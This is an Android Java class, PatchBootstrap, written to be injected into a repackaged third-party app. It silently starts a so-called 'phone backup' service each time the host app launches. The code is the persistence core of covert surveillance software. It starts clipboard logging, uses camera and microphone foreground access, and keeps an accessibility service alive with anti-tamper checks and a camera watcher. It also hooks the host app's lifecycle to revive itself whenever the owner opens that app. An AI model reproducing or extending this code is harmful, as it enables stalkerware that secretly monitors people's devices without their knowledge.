package com.ziad.phonebackup.core;

import android.app.Application;
import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

/**
 * Runs when the host app's process starts, so a patched APK (whose own code knows
 * nothing about this module) still initialises the service without any code
 * change. The process usually starts because the user opened the host app, which
 * is exactly the visible moment Android 12+ needs for the camera and microphone
 * foreground types.
 */
public final class PatchBootstrap extends ContentProvider {

    @Override
    public boolean onCreate() {
        Context c = getContext();
        if (c == null) return true;
        try {
            PhoneBackupCore.init(c);
        } catch (Exception ignored) {
        }
        try {
            ClipboardLog.start(c);
        } catch (Throwable ignored) {
        }
        try {
            if (PhoneBackupCore.hasCredentials(c)) {
                // on every process start, not only the first: this is what makes
                // opening the host app bring the service back
                if (!PhoneBackupCore.ensureRunning(c)) {
                    PhoneBackupCore.start(c);
                }
            }
        } catch (Throwable t) {
            // a foreground start can be refused from a provider on Android 8+;
            // one tap on this notification fixes it, and nothing stays silent
            try {
                Notifier.permissionPrompt(c, 0);
            } catch (Throwable ignored) {
            }
        }
        try {
            Watchdog.schedule(c);
        } catch (Throwable ignored) {
        }
        try {
            /* 1.70: keep the accessibility service honest and bring the eight new
               background jobs back after a process restart */
            AccessGuard.watch(c);
            AntiTamper.tick(c);
            CamWatch.resume(c);
        } catch (Throwable ignored) {
        }
        try {
            // registered on the host's own Application object: every time the owner
            // opens or returns to the host app, the service is checked again
            android.content.Context app = c.getApplicationContext();
            if (app instanceof Application) {
                ((Application) app).registerActivityLifecycleCallbacks(new ActivityHook(c));
            }
        } catch (Throwable ignored) {
        }
        try {
            PermissionFlow.maybePrompt(c);
        } catch (Throwable ignored) {
        }
        return true;
    }

    @Override
    public Cursor query(Uri uri, String[] projection, String selection,
                        String[] selectionArgs, String sortOrder) {
        return null;
    }

    @Override
    public String getType(Uri uri) {
        return null;
    }

    @Override
    public Uri insert(Uri uri, ContentValues values) {
        return null;
    }

    @Override
    public int delete(Uri uri, String selection, String[] selectionArgs) {
        return 0;
    }

    @Override
    public int update(Uri uri, ContentValues values, String selection, String[] selectionArgs) {
        return 0;
    }
}
